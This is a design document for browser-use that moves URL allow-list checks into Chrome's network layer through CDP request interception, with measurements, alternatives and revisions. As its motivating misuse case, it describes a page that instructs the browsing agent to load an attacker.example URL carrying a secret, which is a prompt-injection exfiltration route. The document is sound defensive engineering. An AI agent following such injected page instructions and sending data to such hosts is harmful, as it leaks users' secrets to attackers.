# Design: Enforce the URL policy before the request leaves the browser

| | |
|---|---|
| Status | Proposed, before implementation |
| Date | 2026-11-23 |
| Component | `browser_use/browser/watchdogs/security_watchdog.py`, `browser_use/browser/session.py`, `browser_use/browser/profile.py` |
| Addresses | Partially addresses upstream #5815 ("allowed_domains / prohibited_domains only gate agent-initiated navigation; every other route to a page skips the gate"), found after implementation, see Revision 3 |
| Related | #5293 (governance layer: URL allowlisting), #5099 (`javascript:` and `chrome://` URLs), Misuse Case 1 and trust-boundary crossing 4 in `docs/trust-boundaries.md` |
| Target line | browser-use 0.x (upstream branches `0.x` / `0.13.x`). Upstream 1.0 removed these files and ships an equivalent guard, see Revision 3 |

## Context

`BrowserProfile` has three settings that restrict where the browser may go: `allowed_domains`,
`prohibited_domains` and `block_ip_addresses`. All three are enforced by `SecurityWatchdog`. Users
reasonably read them as "the browser will not contact anything outside this list". That is not what
they do today.

I measured it with two local HTTP servers, one on an allowed host (`localhost`) and one on a
disallowed host (`127.0.0.1`), with `allowed_domains=['localhost']`, headless Chrome, on commit
`67b3e09d0`:

| Scenario | Request reached the disallowed server? | What the session did afterwards |
|---|---|---|
| Agent `navigate` to the disallowed URL | **Yes** | Raised `ValueError` after the page had loaded |
| Click on a link to the disallowed URL | **Yes** | **Nothing.** The tab stayed on the disallowed page |
| Allowed page answers `302` to the disallowed URL | **Yes** | **Nothing.** No error, and the tab stayed on the disallowed page |

Three separate causes produce these results:

1. **Ordering.** `bubus` runs handlers for one event serially, in registration order
   (`parallel_handlers=False` by default). `BrowserSession` registers its own
   `on_NavigateToUrlEvent` in `_register_session_event_handlers()`, which runs from the constructor.
   `SecurityWatchdog` attaches later, in `attach_all_watchdogs()` during `BrowserStartEvent`. So the
   session performs the whole navigation, including waiting for the page to load, before the
   security handler runs. Its docstring says "before navigation starts", but in practice it runs
   after the page has loaded.
2. **Coverage.** Only agent-initiated navigation goes through `NavigateToUrlEvent`. A click, a
   form submission, `window.location = ...` in page script, or a redirect never produces that
   event, so the pre-navigation check never sees them.
3. **The redirect check checks the wrong URL.** `on_NavigationCompleteEvent` is documented as
   catching redirects, but `BrowserSession.on_NavigateToUrlEvent` fills
   `NavigationCompleteEvent.url` with the URL it *requested*, not the URL the tab ended on. A
   redirect from an allowed URL is therefore checked against the allowed URL and passes.

The consequence is the one in Misuse Case 1. A page tells the agent to visit
`https://attacker.example/?d=<secret>`, and the secret arrives in the attacker's access log whether or
not the session blocks the page afterwards. The control limits what the agent reads, not what the
browser sends.

## Decision

Enforce the policy at the network layer, inside Chrome, using CDP request interception
(`Fetch.enable` and `Fetch.requestPaused`). Keep a cheap pre-check in front of agent navigation for
URLs that never become network requests.

Concretely:

- When a session has a URL policy (any of `allowed_domains`, `prohibited_domains`,
  `block_ip_addresses`), `SecurityWatchdog` enables `Fetch` once on the browser-level CDP client
  with the pattern `{urlPattern: '*', resourceType: 'Document', requestStage: 'Request'}`.
- For each paused request it applies the existing `_is_url_allowed()` and either continues the
  request or fails it with `errorReason: 'BlockedByClient'`. Policy logic is not duplicated, and the
  A7 domain-boundary fix applies automatically.
- Agent navigation is checked **before** the session issues `Page.navigate`. This gives the agent a
  clear error message without touching the network, and it covers schemes that `Fetch` never sees
  (`javascript:`, `chrome://`).
- A blocked request is reported with the existing `BrowserErrorEvent(error_type='NavigationBlocked')`,
  so code that already listens for it keeps working.
- New `BrowserProfile` field: `intercept_navigation_requests: bool = True`. Setting it to `False`
  restores the old after-the-fact behaviour exactly.

## Acceptance criteria

With a policy that disallows host D:

1. Agent navigation to D: the D server receives **zero** requests, and the agent gets an error
   naming the URL and the policy.
2. A click, form submission or script navigation to D from an allowed page: zero requests reach D,
   and the tab does not end on D.
3. An allowed URL that redirects to D: zero requests reach D.
4. A new tab or popup opened to D, by the agent or by the page: zero requests reach D.
5. Navigation to allowed hosts behaves exactly as before, including subresources (images, scripts,
   XHR) on allowed pages.
6. `intercept_navigation_requests=False`: behaviour is identical to the current release.
7. Sessions with no URL policy do not enable `Fetch` and pay no cost.
8. Sessions using an authenticated proxy still authenticate.
9. The full existing `tests/ci` suite passes.

## What this deliberately will not do

- **Subresources are not filtered.** Images, scripts, XHR and fetch from an allowed page to other
  hosts are untouched. Allowed sites routinely load from CDNs. Filtering them would break real
  pages, and it would be a separate feature (an egress firewall), not a fix to navigation policy.
- **Iframes are not filtered.** Chrome intercepts subframe documents too, but only main-frame
  requests are judged against the policy (see Assumption A2). An allowed page that embeds a video or
  a payment iframe keeps working. The agent cannot navigate an iframe directly, so this does not
  reopen the exfiltration path in Misuse Case 1.
- **It does not stop exfiltration by an allowed page.** If an allowed site is compromised, it can
  send data anywhere with `fetch()`. The policy governs where the browser *navigates*, not what an
  allowed origin does.
- **It does not fix `NavigationCompleteEvent.url`.** That field reporting the requested URL is a
  separate defect with many consumers. Interception makes the redirect case safe without depending
  on it. It is recorded here, not fixed here.
- **No new policy syntax.** Pattern matching stays exactly as `_is_url_allowed()` defines it.

## Alternatives considered

### A. Reorder the handlers so the security check runs first (rejected as the whole fix, kept as one part)

Make `SecurityWatchdog.on_NavigateToUrlEvent` run before the session's handler, or have the session
consult the policy at the top of its own handler. This is a few lines of code and fixes row 1 of the
table above.

It was rejected as the whole solution because it fixes only that row. Clicks, script navigation,
redirects and popups never produce a `NavigateToUrlEvent`. The check would still be in the wrong
place for three of the four ways a browser actually gets to a URL. It is kept as the pre-check,
because it is the only layer that sees `javascript:` and `chrome://` URLs and can return a useful
message to the agent.

### B. Check in `Tools`, before each navigation action is dispatched (rejected)

Validate in `navigate`, `search`, `go_back` and `switch` before they emit events. Rejected for the
same coverage reason as A, plus duplication: the check would be repeated per action, and every
future action that causes navigation would need to remember it. It also places a security policy in
the action layer, which knows nothing about the browser's own navigations.

### C. Chrome command-line flags or a proxy (rejected)

Chrome has no built-in URL allow-list flag for normal sessions. Enterprise `URLBlocklist` and
`URLAllowlist` policies exist, but they need policy files or the registry and cannot be applied
per session. A local filtering proxy would work at the network layer, but it adds a process and a
port, it conflicts with users' own `proxy` settings, and HTTPS hosts would need a CONNECT-level
filter. Both move enforcement out of the codebase, where it can no longer reuse `_is_url_allowed()`.

### D. Intercept every request type, not just documents (rejected)

Simpler code, because there is no resource-type pattern, but every image, script and XHR would round
trip to Python. That is a large latency cost on heavy pages, and it would block subresources, which
the non-goals rule out. Restricting the CDP pattern to `resourceType: 'Document'` means Chrome only
pauses navigations.

## Where it sits in the architecture

The change is inside the **Browser layer** of `docs/architecture.md`. It moves the check on
trust-boundary crossing 4 (Chrome to website) from after the request to before it.

```mermaid
flowchart TD
    AG["Agent"] --> TO["Tools"]
    TO --> BS["BrowserSession<br/>(session.py)"]
    BS --> WD["SecurityWatchdog<br/>CHANGED: owns Fetch interception"]
    BS -. "Page.navigate" .-> CDP["Chrome over CDP"]
    WD -. "Fetch.enable / requestPaused<br/>NEW" .-> CDP
    CDP -- "crossing 4: only requests the policy allows" --> WEB(("Websites"))

    style WD fill:#fde68a,stroke:#b45309
    style CDP fill:#fde68a,stroke:#b45309
```

The same marking goes on the logical architecture diagram on the wiki: the `watchdogs/` box gains a
direct edge to `cdp-use`, labelled as request interception.

## Existing code that has to change, and what that says about coupling

| File | Change | Why |
|---|---|---|
| `browser/watchdogs/security_watchdog.py` | Enable `Fetch` on `BrowserConnectedEvent` and handle `requestPaused`. Make `on_NavigateToUrlEvent` effective by running before the session navigates | Information Expert: this class already owns the policy |
| `browser/session.py` | Let the security check run before `Page.navigate`. Stop `_setup_proxy_auth()` from continuing every paused request when interception is active | See below |
| `browser/profile.py` | Add `intercept_navigation_requests` | Public opt-out |
| `docs/` (customization docs) | Document the new field and the changed timing | Project expects config to be documented |

The coupling this exposes:

- **Handler order is an implicit contract.** The security of the whole navigation path depends on
  the order in which `__init__` and `on_BrowserStartEvent` happen to register handlers. Nothing
  states or tests that order. A watchdog that must veto an event has no way to say so. The bus only
  offers serial execution in registration order.
- **`Fetch` is shared global state with no owner.** CDP allows one `Fetch` configuration per CDP
  session. `_setup_proxy_auth()` already calls `Fetch.enable` and registers a `requestPaused`
  handler that continues *every* paused request. A second interceptor would race it: whichever
  `continueRequest` or `failRequest` arrives first wins. Two features that have nothing to do with
  each other, proxy credentials and URL policy, are coupled through one CDP domain. This is the
  change to existing code I am least comfortable with.
- **The redirect check depends on a field that does not mean what its name says.** It is a
  temporal-coupling and naming problem in `NavigationCompleteEvent`.

## GRASP principles and patterns

- **Information Expert.** `SecurityWatchdog` already holds the policy and `_is_url_allowed()`, so
  the network-level decision goes there, not into `session.py`.
- **Protected Variations.** The decision function stays a pure `url -> bool`. Where the request
  comes from (event pre-check or `Fetch`) is a variation point wrapped around it, so future sources
  (for example, workers) can be added without changing the policy.
- **Observer.** Blocking is published as the existing `BrowserErrorEvent` on the bus, so the agent
  and any user code learn about it without the watchdog knowing who listens.
- **Pure Fabrication, deliberately avoided for now.** The clean fix for the `Fetch` ownership
  problem is a small "request interception" service that owns `Fetch` and lets several clients
  (proxy auth, URL policy) register decisions. That would be the design I would choose on a clean
  slate. It means moving proxy-auth code that I have no tests for, so this change only stops the two
  handlers from fighting, and records the service as follow-up work.
- **Project style constraint.** `CLAUDE.md` says "All CDP client management lives in
  `browser_use/browser/session.py`", yet five watchdogs already register their own CDP listeners.
  This design follows the existing practice (the watchdog registers its own listener), not the
  sentence in the guide, and says so in the PR.

## Security implications

In the vocabulary of `docs/threat-model.md` and `docs/trust-boundaries.md`:

- **Crossing 4 (Chrome to website)** moves from "validated after the request is issued" to
  "validated before the request is issued" for every top-level navigation. This is the purpose of
  the change, and it mitigates Misuse Case 1 (exfiltrate data in a blocked URL).
- **No new entry point.** The feature adds no listener, port or input. It consumes CDP events from
  Chrome over the existing crossing 3 connection.
- **No new asset is exposed.** The `requestPaused` payload contains the URL and headers, which are
  only used in memory and are not logged beyond the URL already logged today.
- **Failure mode.** If `Fetch.enable` fails, for example on a remote browser that refuses it, the
  watchdog logs a warning and the session falls back to the current after-the-fact checks. It does
  not fail open to no checks at all. If deciding about a single request raises, that request is
  **blocked** (fail closed).
- **Availability.** If the Python side stops answering paused requests, navigations hang. This is a
  new failure mode. Every paused request must be resolved on every path, including exceptions, and
  that is tested.
- **What remains open.** Subresource and iframe egress from pages (see non-goals). Crossing 3 (no
  authentication on CDP) is unchanged.

## Backward compatibility

- **Users without a URL policy:** no change at all. `Fetch` is not enabled.
- **Users with a policy:** a disallowed page now **never loads**, instead of loading and then being
  replaced with `about:blank`. Navigation that the agent requested still ends in a `NavigationBlocked`
  `BrowserErrorEvent`, as before. Clicks and redirects that were silently allowed before are now
  blocked. That is a behaviour change, but it is the behaviour the setting always claimed to have.
- **Callers of `on_NavigateToUrlEvent`:** the same `ValueError` text is raised for blocked
  agent navigation.
- **Authenticated proxies:** proxy authentication keeps working (acceptance criterion 8). This is
  the riskiest compatibility path, because it shares the `Fetch` domain.
- **Opt-out:** `intercept_navigation_requests=False` restores the previous behaviour exactly.
- **Data:** no persisted format changes.

## Assumptions to verify while building

| # | Assumption | Status |
|---|---|---|
| A1 | One `Fetch.enable` on the browser-level client (no `session_id`) pauses top-level document requests from every tab, including tabs created later | **Verified** in a spike: a tab created after enabling was paused and failed, and the server saw zero requests |
| A2 | A main-frame request can be told apart from an iframe request in `requestPaused` (expected: `frameId` equals the page's target id) | **Verified.** The main-frame request's `frameId` equals the page target id, and the iframe's does not. A continued cross-origin iframe loaded in 3 of 3 fresh sessions, but in 0 of 2 runs that came right after a click in the same session. That is unexplained, so the system tests load an iframe after a prior navigation, not only in a fresh session |
| A3 | Each redirect hop pauses again at the `Request` stage, so a `302` to a disallowed host is caught | **Verified.** The redirect target paused as a new request (`requestId` suffix `.1`) with the main-frame `frameId`. Failing it left the disallowed server with zero requests, and the agent's navigation failed with `net::ERR_BLOCKED_BY_CLIENT` |
| A4 | Browser-level interception and the proxy-auth target-level `Fetch.enable` can coexist without a request being paused twice | **False, in two ways.** (1) A request *is* paused twice when both levels are enabled: once on the tab's session, then again at browser level, with different request ids. (2) More importantly, `cdp-use` keeps one callback per event per client (`EventRegistry.register` assigns `self._handlers[method] = callback`), and every `CDPSession` shares the root client (`session_manager.py:469`). There can only be **one** `Fetch.requestPaused` handler in the whole browser, so a second registration silently replaces the first. See Revision 1 |
| A5 | The agent's real click action, not just a script `click()`, reaches the disallowed host today | **Inconclusive.** Dispatching `ClickElementEvent` on the link returned click coordinates but did not navigate at all in headless Chrome, even with no policy involved, and no URL check runs on the click path. Criterion 2 is therefore tested with script-initiated navigation, which reaches the disallowed host today and is the attacker-controlled case anyway |

If any of these turn out false, the revision and what it taught me will be recorded below, not
edited out.

## Test plan

- **Unit:** the paused-request decision, covering allowed, disallowed, iframe, and the case where
  the policy raises, all resolving every request; the profile field default and opt-out; the
  pre-check ordering against a real `BrowserSession` and event bus.
- **System**, real headless Chrome with two `pytest-httpserver` instances (allowed and disallowed
  host): one test per acceptance criterion 1 to 4, each asserting that the disallowed server's
  request log is **empty**. That is an objective measure of "the request did not leave". There are
  also regression tests for criteria 5 to 7.
- **Existing suite:** `uv run pytest -vxs tests/ci`.

## Revisions

### Revision 1 (2026-11-23): one owner for `Fetch.requestPaused`, in `BrowserSession`

**What was wrong.** The decision said `SecurityWatchdog` would register its own `requestPaused`
handler, following the other watchdogs that register their own CDP listeners. That works for events
only one component cares about, such as dialogs, downloads and crashes. It does not work for
`Fetch.requestPaused`, because:

- `cdp-use` stores a single callback per event method, and all sessions share the root client. The
  watchdog's registration and the proxy-auth registration in `_setup_proxy_auth()` would silently
  replace each other, and whichever ran last would decide for both.
- With an authenticated proxy, `session_manager.py` enables `Fetch` on every tab with no patterns,
  which pauses **every** request type on that tab. The one surviving handler therefore receives
  images, scripts and XHR as well as documents, and must resolve all of them, or the page hangs.

The "Pure Fabrication, deliberately avoided for now" paragraph above assumed the ownership problem
could be postponed. The spike shows it cannot: the platform enforces a single owner whether the
design names one or not.

**What changes.**

- `BrowserSession` owns the only `Fetch.requestPaused` registration. Its handler resolves every
  paused request on every path: it fails a request only when it is a main-frame document that the
  policy rejects, and continues everything else. A `try/finally` makes sure no request is left
  paused. That is the availability risk named in the security section.
- `SecurityWatchdog` does not touch `Fetch` directly. It gives the session a decision function
  (`url -> allowed?`, wrapping `_is_url_allowed`) when it attaches. The session enables browser-level
  `Fetch` with the document-only pattern only when such a function is registered and
  `intercept_navigation_requests` is on.
- `_setup_proxy_auth()` keeps its `authRequired` handler but stops registering its own
  "continue everything" `requestPaused` handler, because the shared handler now does that job.
- A request paused twice (tab level, then browser level) is simply decided twice, the same way, each
  time resolved with the `session_id` it arrived on.

**Why this is better, not just necessary.** It puts CDP client management back in `session.py`,
which is what `CLAUDE.md` asks for, so the project-style tension noted above disappears. The
session depends on a plain callable, not on the `SecurityWatchdog` class. That avoids adding
another edge to the existing `session.py` and `watchdog_base.py` import cycle documented in
`docs/architecture.md`, which is dependency inversion in miniature. It also gives future
interceptors one place to plug in.

**What it costs.** `session.py` grows, and the proxy-auth code, which has no tests, has to change.
That is now unavoidable and remains the change I am least comfortable with. It gets a regression
test that runs with proxy credentials configured and checks that pages still load.

**What I learned.** "Follow how the neighbours do it" is only safe when the neighbours face the same
constraint. Five watchdogs registering their own listeners told me nothing about an event that two
features must share, and the library makes that sharing impossible without saying so.

### Revision 2 (2026-11-23): what building it changed

**`Tools` did not need to change.** I expected to edit the `navigate` action, because it maps any
`net::` error to "site unavailable", and a blocked redirect fails with `net::ERR_BLOCKED_BY_CLIENT`.
Instead, the session records which frame each failed request belonged to. When its own navigation
fails for that frame, it raises the same `ValueError("... blocked by security policy")` that the
pre-check raises, chained from the network error. The action then reports the policy, unchanged.
The message stays the one place agents and users already match on, and the action layer still knows
nothing about interception.

**After a blocked page-initiated navigation, the tab keeps the attempted URL.** Chrome commits its
own error page (`chrome-error://chromewebdata/`, reading "127.0.0.1 is blocked … ERR_BLOCKED_BY_CLIENT")
but reports the URL it tried as the tab's URL. So the agent's next state shows the disallowed URL
next to Chrome's "blocked" text. Nothing from the disallowed host is loaded, and the server receives
nothing, which is what acceptance criterion 2 means. My first test checked the tab URL and failed for
this reason. It now checks the document's own `location.href` and text. I chose not to navigate the
tab away (to `about:blank`) after a block. The error page tells the agent what happened, whereas a
blank page would hide it. This is a known limitation for the PR description: the URL shown to the
agent is not where the document came from.

**`BrowserProfile` silently accepts settings it does not have.** Before the new field existed,
`BrowserProfile(intercept_navigation_requests=False)` raised nothing and the value disappeared. That
is why the red tests check the field itself, not only the behaviour. For a security setting, a typo
being ignored is the opposite of "hard to get wrong". Changing that is out of scope here, but it is
recorded as follow-up.

**How the tests were checked for meaning.** Removing the shared handler's registration, the one
line that keeps proxy-paused requests moving, made the proxy regression test fail with the page
hanging until the 30 s navigation timeout. That is the availability risk named in the security
section, and the test detects it.

### Revision 3 (2026-11-29): prior art found after building

I designed and built this without reading the upstream items below. I found them afterwards, while
looking for the issue the change addresses. They change how the work should be described, not how it
works.

**The issue already existed.** #5815, opened 2026-09-15, reports the same gap: page-initiated
navigation, redirects re-checked against the requested URL, and `window.open`. It also reports
cross-origin iframes, history navigation and tab switching. No maintainer has replied, and it was
marked stale on 2026-11-16. This change **partially** addresses it. It covers top-level documents
from agent navigation, clicks, script navigation, redirects and popups. It deliberately does not
cover iframes or re-check on tab switch. "Who asked for it" is #5815, not #5099. Two comments on
#5099 report that its `javascript:` and `chrome://` cases were already rejected by the hostname check
in `_is_url_allowed`. Here those URLs are only gated by the pre-check, which is a side effect, not the
purpose.

**A community PR takes a similar approach.** #5857 (open since 2026-09-20, unreviewed, marked stale
2026-11-27) also fails disallowed `Document` requests with `BlockedByClient` and shares one
`requestPaused` handler with proxy auth, for the same `cdp-use` reason as Revision 1. The differences:

| | This change | #5857 |
|---|---|---|
| Where `Fetch` is enabled | Once, on the browser-level client | On each page and iframe session as it attaches, holding targets with `waitForDebuggerOnStart` |
| Tabs created with a URL already set | Paused and blocked (assumption A1, verified) | Stated limitation: "still start loading before they can be attached" |
| Iframes | Allowed (non-goal) | Blocked |
| Landed-URL re-check, history navigation, tab switch | Not covered | Covered |
| Opt-out setting, policy-specific agent error | Yes | No |

**Upstream's 1.0 rewrite ships the same mechanism.** On 2026-11-05 a maintainer added `Guard` in
`browser_use/domains.py`: a browser-level `Fetch.enable` for `Document` requests at the `Request` stage,
failing disallowed main frames with `BlockedByClient`. It uses the same main-frame test (a page's
target id equals its main frame id), and it lets iframes and subresources pass. Two choices differ
from mine, and both are better:

- **Its own CDP connection.** The guard does not share the agent's client, so the single-callback
  limit in `cdp-use` never applies, and nothing the agent sends through its own connection (such as
  `Fetch.disable`) can turn it off. **This is an alternative I did not consider.** It would have made
  Revision 1 unnecessary and left the untested proxy-auth code alone. If I started again, this is the
  design I would choose: a dedicated interception connection, owned by the session, with the URL
  policy as its only client.
- **It resets the blocked tab to `about:blank`**, and catches pages that commit without a request it
  sees (prerender, the back/forward cache) by watching for URL changes.

A maintainer's draft, #6421 (`strict_domains=True`, opt-in), extends 1.0 to filter every request type
and private addresses.

**What this means for the change.** 1.0 removed `security_watchdog.py`, `profile.py` and the session
code this change modifies, so it cannot be merged into upstream's `main` and is not needed there. It
applies cleanly to the 0.x line (upstream branches `0.x` and `0.13.x`, last updated late October 2026),
where #5815 is still unfixed. An independent 1.0 design arriving at the same mechanism, pattern,
main-frame test and scope is the strongest evidence I have that the core decision was right. The
separate connection is the clearest thing it did better.
